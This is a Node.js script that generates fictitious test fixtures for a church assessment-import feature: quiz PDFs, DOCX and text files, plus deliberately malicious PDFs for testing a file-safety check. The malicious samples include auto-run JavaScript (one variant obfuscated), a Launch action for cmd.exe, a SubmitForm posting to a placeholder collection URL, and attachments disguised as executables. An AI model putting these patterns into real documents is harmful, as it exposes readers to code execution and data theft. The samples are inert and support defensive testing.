#!/usr/bin/env node
// Gera os documentos FICTÍCIOS usados nos testes da importação de avaliações (Missão 03).
// Uso: node scripts/gerar-documentos-ficticios-importacao.mjs [pasta]
// Nenhum conteúdo real de igreja ou aluno é usado.
import { mkdirSync, writeFileSync } from "node:fs";
import { join } from "node:path";
import { zipSync, strToU8, zlibSync } from "fflate";

const dir = process.argv[2] ?? "tests/fixtures/importacao";
mkdirSync(dir, { recursive: true });

// ---------- PDF mínimo (Helvetica, WinAnsiEncoding) ----------
const WIN = { "—": 0x97, "–": 0x96, "“": 0x93, "”": 0x94, "‘": 0x91, "’": 0x92, "…": 0x85, "•": 0x95 };
function winAnsi(text) {
  const out = [];
  for (const ch of text) {
    const c = ch.codePointAt(0);
    if (WIN[ch]) out.push(WIN[ch]);
    else if (c < 256) out.push(c);
    else out.push(0x3f);
  }
  return out;
}
const pdfString = text => {
  const bytes = winAnsi(text);
  let s = "(";
  for (const b of bytes) s += b === 0x28 || b === 0x29 || b === 0x5c ? "\\" + String.fromCharCode(b) : b > 126 ? "\\" + b.toString(8).padStart(3, "0") : String.fromCharCode(b);
  return s + ")";
};

function makePdf(pages, { image = false } = {}) {
  const objs = [];
  const add = body => { objs.push(body); return objs.length; };
  const catalog = add(null), pagesObj = add(null), font = add("<< /Type /Font /Subtype /Type1 /BaseFont /Helvetica /Encoding /WinAnsiEncoding >>");
  let img = null;
  if (image) {
    const w = 60, h = 80, pixels = Buffer.alloc(w * h, 0);
    for (let y = 0; y < h; y++) for (let x = 0; x < w; x++) pixels[y * w + x] = (y % 6 < 2 && x > 5 && x < 55) ? 40 : 235;
    img = add({ dict: `<< /Type /XObject /Subtype /Image /Width ${w} /Height ${h} /ColorSpace /DeviceGray /BitsPerComponent 8 /Length ${pixels.length} >>`, stream: pixels });
  }
  const kids = [];
  for (const lines of pages) {
    let content;
    if (image) content = "q 535 0 0 750 30 40 cm /Im1 Do Q";
    else {
      content = "BT /F1 11 Tf 14 TL 56 790 Td\n" + lines.map(l => pdfString(l) + " Tj T*").join("\n") + "\nET";
    }
    const stream = Buffer.from(content, "latin1");
    const c = add({ dict: `<< /Length ${stream.length} >>`, stream });
    const res = image ? `<< /XObject << /Im1 ${img} 0 R >> >>` : `<< /Font << /F1 ${font} 0 R >> >>`;
    kids.push(add(`<< /Type /Page /Parent ${pagesObj} 0 R /MediaBox [0 0 595 842] /Resources ${res} /Contents ${c} 0 R >>`));
  }
  objs[catalog - 1] = `<< /Type /Catalog /Pages ${pagesObj} 0 R >>`;
  objs[pagesObj - 1] = `<< /Type /Pages /Kids [${kids.map(k => k + " 0 R").join(" ")}] /Count ${kids.length} >>`;
  const parts = [Buffer.from("%PDF-1.4\n%\xe2\xe3\xcf\xd3\n", "latin1")];
  const offsets = [];
  let pos = parts[0].length;
  objs.forEach((o, i) => {
    offsets.push(pos);
    const chunk = typeof o === "string"
      ? Buffer.from(`${i + 1} 0 obj\n${o}\nendobj\n`, "latin1")
      : Buffer.concat([Buffer.from(`${i + 1} 0 obj\n${o.dict}\nstream\n`, "latin1"), o.stream, Buffer.from("\nendstream\nendobj\n", "latin1")]);
    parts.push(chunk); pos += chunk.length;
  });
  const xref = "xref\n0 " + (objs.length + 1) + "\n0000000000 65535 f \n" + offsets.map(o => String(o).padStart(10, "0") + " 00000 n \n").join("");
  parts.push(Buffer.from(xref + `trailer\n<< /Size ${objs.length + 1} /Root ${catalog} 0 R >>\nstartxref\n${pos}\n%%EOF\n`, "latin1"));
  return Buffer.concat(parts);
}

const paginate = (lines, per = 50) => { const pages = []; for (let i = 0; i < lines.length; i += per) pages.push(lines.slice(i, i + per)); return pages; };

const OBJETIVA = [
  "Igreja Fictícia Esperança — EBD",
  "Avaliação Fictícia: Os Patriarcas",
  "Instruções: marque apenas uma alternativa em cada questão.",
  "",
  "1. Quem construiu a arca?",
  "A) Moisés", "B) Noé", "C) Abraão", "D) Josué",
  "Resposta: B",
  "Referência: Gênesis 6:14",
  "",
  "2) Quem foi chamado para sair de Ur dos Caldeus? (2 pontos)",
  "A) Abraão", "B) Isaque", "C) Jacó", "D) Labão",
  "Resposta: A",
  "Referência: Gênesis 12:1",
  "",
  "3. Qual filho de Jacó foi vendido pelos irmãos?",
  "A) Rúben", "B) Judá", "C) José", "D) Benjamim",
  "Resposta: C",
  "",
  "4. Jacó teve o nome mudado para Israel.",
  "A) Verdadeiro", "B) Falso",
  "Resposta: Verdadeiro",
];

const QUESTOES_SEM_RESPOSTA = [
  "Avaliação Fictícia: Reis de Israel",
  "Instruções: responda conforme a lição.",
  "",
  "Questão 01. Quem foi o primeiro rei de Israel?",
  "a) Davi", "b) Saul", "c) Salomão",
  "",
  "Questão 02. Quem construiu o primeiro templo em Jerusalém?",
  "a) Salomão", "b) Davi", "c) Roboão",
  "",
  "Questão 03. Quais destes foram profetas? Assinale todas as corretas.",
  "a) Elias", "b) Eliseu", "c) Acabe", "d) Natã",
  "",
  "Questão 04. Davi venceu Golias com uma funda e uma pedra.",
  "( ) Verdadeiro ( ) Falso",
  "",
  "Questão 05. Complete: O Senhor é o meu ______; nada me faltará.",
];
const GABARITO_PAGINA = ["GABARITO", "1 — B", "2 — A", "3 — A, B e D", "4 — Verdadeiro", "5 — pastor"];

const DISCURSIVA = [
  "Avaliação Fictícia Discursiva: O Sermão do Monte",
  "",
  "Pergunta 1. Explique o que Jesus ensinou sobre o sal da terra em Mateus 5:13. (3 pontos)",
  "Resposta esperada: Os discípulos devem preservar e dar sabor ao mundo com o testemunho.",
  "Critérios: citar preservação e testemunho.",
  "",
  "Pergunta 2. Por que devemos amar os inimigos segundo Mateus 5:44?",
  "",
  "Pergunta 3. Escreva com suas palavras o significado de Mateus 6:33.",
  "Pontos: 2",
];

writeFileSync(join(dir, "prova-objetiva.pdf"), makePdf(paginate(OBJETIVA)));
writeFileSync(join(dir, "prova-gabarito-separado.pdf"), makePdf([QUESTOES_SEM_RESPOSTA, GABARITO_PAGINA]));
writeFileSync(join(dir, "prova-discursiva.pdf"), makePdf(paginate(DISCURSIVA)));
writeFileSync(join(dir, "prova-escaneada.pdf"), makePdf([[], []], { image: true }));
writeFileSync(join(dir, "arquivo-invalido.pdf"), Buffer.from("Este arquivo não é um PDF de verdade.\n", "utf8"));

// ---------- Missão 03.1: PDFs com Content Credentials (C2PA) e PDFs maliciosos (todos fictícios) ----------
// Monta um PDF a partir de objetos: string (dicionário) ou {dict, stream}. O objeto 1 é sempre o catálogo.
// Com `objStm`, os objetos sem stream vão para um object stream compactado e a tabela vira um xref stream,
// como fazem o Acrobat e outros editores modernos.
function buildPdf(objects, { objStm = false } = {}) {
  const parts = [Buffer.from("%PDF-1.7\n%\xe2\xe3\xcf\xd3\n", "latin1")];
  let pos = parts[0].length;
  const entries = [[0, 0, 65535]];
  const push = buf => { parts.push(buf); pos += buf.length; };
  const plain = [], packed = [];
  objects.forEach((o, i) => ((objStm && typeof o === "string") ? packed : plain).push([i + 1, o]));
  for (const [n, o] of plain) {
    entries[n] = [1, pos, 0];
    push(typeof o === "string" ? Buffer.from(`${n} 0 obj\n${o}\nendobj\n`, "latin1")
      : Buffer.concat([Buffer.from(`${n} 0 obj\n${o.dict.replace("__LEN__", String(o.stream.length))}\nstream\n`, "latin1"), o.stream, Buffer.from("\nendstream\nendobj\n", "latin1")]));
  }
  if (!objStm) {
    const size = objects.length + 1;
    const xref = "xref\n0 " + size + "\n0000000000 65535 f \n" + entries.slice(1).map(e => String(e[1]).padStart(10, "0") + " 00000 n \n").join("");
    push(Buffer.from(xref + `trailer\n<< /Size ${size} /Root 1 0 R >>\nstartxref\n${pos - xref.length}\n%%EOF\n`, "latin1"));
    return Buffer.concat(parts);
  }
  const stmNum = objects.length + 1, xrefNum = objects.length + 2;
  let head = "", body = "";
  packed.forEach(([n, o], i) => { head += n + " " + body.length + " "; body += o + "\n"; entries[n] = [2, stmNum, i]; });
  const raw = Buffer.from(head + body, "latin1"), z = Buffer.from(zlibSync(raw));
  entries[stmNum] = [1, pos, 0];
  push(Buffer.concat([Buffer.from(`${stmNum} 0 obj\n<< /Type /ObjStm /N ${packed.length} /First ${head.length} /Filter /FlateDecode /Length ${z.length} >>\nstream\n`, "latin1"), z, Buffer.from("\nendstream\nendobj\n", "latin1")]));
  entries[xrefNum] = [1, pos, 0];
  const rows = Buffer.alloc((xrefNum + 1) * 7);
  entries.forEach((e, i) => { if (!e) return; rows[i * 7] = e[0]; rows.writeUInt32BE(e[1], i * 7 + 1); rows.writeUInt16BE(e[2], i * 7 + 5); });
  const xz = Buffer.from(zlibSync(rows));
  const xrefAt = pos;
  push(Buffer.concat([Buffer.from(`${xrefNum} 0 obj\n<< /Type /XRef /Size ${xrefNum + 1} /W [1 4 2] /Root 1 0 R /Filter /FlateDecode /Length ${xz.length} >>\nstream\n`, "latin1"), xz, Buffer.from("\nendstream\nendobj\n", "latin1")]));
  push(Buffer.from(`startxref\n${xrefAt}\n%%EOF\n`, "latin1"));
  return Buffer.concat(parts);
}

// Caixa JUMBF mínima de um manifesto C2PA ("jumb" > "jumd" com o UUID e o rótulo "c2pa").
function jumbfC2pa() {
  const box = (type, payload) => { const b = Buffer.alloc(8 + payload.length); b.writeUInt32BE(b.length, 0); b.write(type, 4, "latin1"); payload.copy(b, 8); return b; };
  const uuid = Buffer.from("6332706100110010800000aa00389b71", "hex");
  const jumd = box("jumd", Buffer.concat([uuid, Buffer.from([0x03]), Buffer.from("c2pa\0", "latin1")]));
  const claim = box("json", Buffer.from(JSON.stringify({ claim_generator: "Gerador fictício de testes EBD Manager", title: "prova-ficticia.pdf", assertions: ["c2pa.actions"] })));
  return box("jumb", Buffer.concat([jumd, claim]));
}

const PAGE_TEXT = ["Avaliação Fictícia com Content Credentials", "1. Quem construiu a arca?", "A) Moisés", "B) Noé", "Resposta: B", "Referência: Gênesis 6:14"];
const pageContent = Buffer.from("BT /F1 11 Tf 14 TL 56 790 Td\n" + PAGE_TEXT.map(l => pdfString(l) + " Tj T*").join("\n") + "\nET", "latin1");
// Objetos 2 a 5 comuns: páginas, página, conteúdo, fonte. `extra` acrescenta objetos a partir do 6.
function docWith({ catalog = "", page = "", extra = [], objStm = false } = {}) {
  return buildPdf([
    `<< /Type /Catalog /Pages 2 0 R ${catalog} >>`,
    "<< /Type /Pages /Kids [3 0 R] /Count 1 >>",
    `<< /Type /Page /Parent 2 0 R /MediaBox [0 0 595 842] /Resources << /Font << /F1 5 0 R >> >> /Contents 4 0 R ${page} >>`,
    { dict: "<< /Length __LEN__ >>", stream: pageContent },
    "<< /Type /Font /Subtype /Type1 /BaseFont /Helvetica /Encoding /WinAnsiEncoding >>",
    ...extra,
  ], { objStm });
}
const embedded = (bytes, subtype = "/application#2Fc2pa", compress = true) => {
  const data = compress ? Buffer.from(zlibSync(bytes)) : bytes;
  return { dict: `<< /Type /EmbeddedFile /Subtype ${subtype} /Length __LEN__ ${compress ? "/Filter /FlateDecode " : ""}/Params << /Size ${bytes.length} >> >>`, stream: data };
};
const filespec = (name, rel = "/C2PA_Manifest", ef = 7) => `<< /Type /Filespec /F (${name}) /UF (${name}) /Desc (Content Credentials) /AFRelationship ${rel} /EF << /F ${ef} 0 R >> >>`;
const C2PA_CATALOG = "/AF [6 0 R] /Names << /EmbeddedFiles << /Names [(manifest.c2pa) 6 0 R] >> >>";

writeFileSync(join(dir, "prova-content-credentials.pdf"), docWith({ catalog: C2PA_CATALOG, extra: [filespec("manifest.c2pa"), embedded(jumbfC2pa())] }));
writeFileSync(join(dir, "prova-content-credentials-objstm.pdf"), docWith({ catalog: C2PA_CATALOG, extra: [filespec("manifest.c2pa"), embedded(jumbfC2pa())], objStm: true }));
writeFileSync(join(dir, "prova-com-link.pdf"), docWith({ page: "/Annots [6 0 R]", extra: ["<< /Type /Annot /Subtype /Link /Rect [56 700 300 720] /A << /S /URI /URI (https://www.bibliaonline.com.br/) >> >>"] }));
const MZ = Buffer.concat([Buffer.from("MZ\x90\x00", "latin1"), Buffer.alloc(60, 0), Buffer.from("This program cannot be run in DOS mode.", "latin1")]);
writeFileSync(join(dir, "malicioso-javascript.pdf"), docWith({ catalog: "/OpenAction 6 0 R", extra: ["<< /Type /Action /S /JavaScript /JS (app.alert\\('teste'\\)) >>"] }));
writeFileSync(join(dir, "malicioso-javascript-oculto.pdf"), docWith({ catalog: "/OpenAction 6 0 R", extra: ["<< /Type /Action /S /J#61vaScript /J#53 (app.alert\\(1\\)) >>"], objStm: true }));
writeFileSync(join(dir, "malicioso-launch.pdf"), docWith({ catalog: "/OpenAction << /S /Launch /F (cmd.exe) >>" }));
writeFileSync(join(dir, "malicioso-submitform.pdf"), docWith({ page: "/AA << /O << /S /SubmitForm /F (https://exemplo.invalid/coleta) >> >>" }));
writeFileSync(join(dir, "malicioso-uri-automatico.pdf"), docWith({ catalog: "/OpenAction << /S /URI /URI (https://exemplo.invalid/) >>" }));
writeFileSync(join(dir, "malicioso-xfa.pdf"), docWith({ catalog: "/AcroForm << /Fields [] /XFA 6 0 R >>", extra: [{ dict: "<< /Length __LEN__ >>", stream: Buffer.from("<xdp:xdp/>") }] }));
writeFileSync(join(dir, "malicioso-anexo-exe.pdf"), docWith({ catalog: "/Names << /EmbeddedFiles << /Names [(atualizacao.exe) 6 0 R] >> >>", extra: [filespec("atualizacao.exe", "/Unspecified"), embedded(MZ, "/application#2Foctet-stream")] }));
writeFileSync(join(dir, "malicioso-anexo-comum.pdf"), docWith({ catalog: "/Names << /EmbeddedFiles << /Names [(respostas.txt) 6 0 R] >> >>", extra: [filespec("respostas.txt", "/Data"), embedded(Buffer.from("1-B 2-C"), "/text#2Fplain")] }));
writeFileSync(join(dir, "malicioso-c2pa-falso.pdf"), docWith({ catalog: C2PA_CATALOG, extra: [filespec("manifest.c2pa"), embedded(MZ)] }));
writeFileSync(join(dir, "malicioso-c2pa-executavel.pdf"), docWith({ catalog: "/AF [6 0 R]", extra: [filespec("manifest.exe"), embedded(jumbfC2pa())] }));
writeFileSync(join(dir, "malicioso-anexo-sem-filespec.pdf"), docWith({ extra: [embedded(MZ, "/application#2Foctet-stream")] }));

// ---------- DOCX com numeração automática do Word ----------
const esc = s => s.replace(/&/g, "&amp;").replace(/</g, "&lt;").replace(/>/g, "&gt;");
const para = (text, num) => `<w:p>${num ? `<w:pPr><w:numPr><w:ilvl w:val="${num.lvl}"/><w:numId w:val="${num.id}"/></w:numPr></w:pPr>` : ""}<w:r><w:t xml:space="preserve">${esc(text)}</w:t></w:r></w:p>`;
const Q = t => para(t, { id: 1, lvl: 0 });
const A = t => para(t, { id: 1, lvl: 1 });
const DOCX_BODY = [
  para("Avaliação Fictícia DOCX: Vida de Moisés"),
  para("Instruções: leia Êxodo 3 antes de responder."),
  `<w:p><w:r><w:t>Texto</w:t></w:r><w:r><w:delText>apagado</w:delText></w:r><w:r><w:instrText>MACROBUTTON</w:instrText></w:r><w:r><w:t xml:space="preserve"> visível &amp; seguro</w:t></w:r></w:p>`,
  Q("Onde Moisés viu a sarça ardente?"), A("No monte Horebe"), A("No Egito"), A("Em Canaã"),
  Q("Moisés tirou as sandálias diante da sarça. (V ou F)"),
  Q("Quantas pragas vieram sobre o Egito?"), A("Sete"), A("Dez"), A("Doze"),
  Q("Complete: Eu Sou o que ______."),
  Q("Descreva a missão que Deus deu a Moisés em Êxodo 3:10."),
  para("GABARITO"), para("1 — A"), para("2 — Verdadeiro"), para("3 — B"), para("4 — Sou"), para("5 — Discursiva"),
].join("");
const NUMBERING = `<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<w:numbering xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main">
<w:abstractNum w:abstractNumId="0"><w:lvl w:ilvl="0"><w:start w:val="1"/><w:numFmt w:val="decimal"/><w:lvlText w:val="%1."/></w:lvl><w:lvl w:ilvl="1"><w:start w:val="1"/><w:numFmt w:val="upperLetter"/><w:lvlText w:val="%2)"/></w:lvl></w:abstractNum>
<w:num w:numId="1"><w:abstractNumId w:val="0"/></w:num>
</w:numbering>`;
const docx = (body, extra = {}) => zipSync({
  "[Content_Types].xml": strToU8(`<?xml version="1.0" encoding="UTF-8"?><Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"><Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/><Default Extension="xml" ContentType="application/xml"/><Override PartName="/word/document.xml" ContentType="application/vnd.openxmlformats-officedocument.wordprocessingml.document.main+xml"/></Types>`),
  "_rels/.rels": strToU8(`<?xml version="1.0" encoding="UTF-8"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/officeDocument" Target="word/document.xml"/></Relationships>`),
  "word/document.xml": strToU8(`<?xml version="1.0" encoding="UTF-8" standalone="yes"?><w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main"><w:body>${body}</w:body></w:document>`),
  "word/numbering.xml": strToU8(NUMBERING),
  ...extra,
});
writeFileSync(join(dir, "prova-revista.docx"), docx(DOCX_BODY));
writeFileSync(join(dir, "prova-com-macro.docx"), docx(para("1. Pergunta?"), { "word/vbaProject.bin": new Uint8Array([1, 2, 3, 4]) }));

// ---------- Texto colado e gabarito à parte ----------
writeFileSync(join(dir, "prova-colada.txt"), `Avaliação Fictícia: Parábolas de Jesus

1) Na parábola do semeador, o que representa a semente?
A. A Palavra de Deus
B. O dinheiro
C. A chuva

2) Quantas ovelhas o pastor deixou para buscar a perdida?
A. 90
B. 99
C. 100

3) Verdadeiro ou falso: o filho pródigo voltou para a casa do pai.

4) Leia Lucas 10:25-37 e explique quem é o nosso próximo.
`);
writeFileSync(join(dir, "gabarito-separado.txt"), "1-A, 2-B; 3-Verdadeiro; 4-Discursiva\n");
console.log("Documentos fictícios gerados em " + dir);
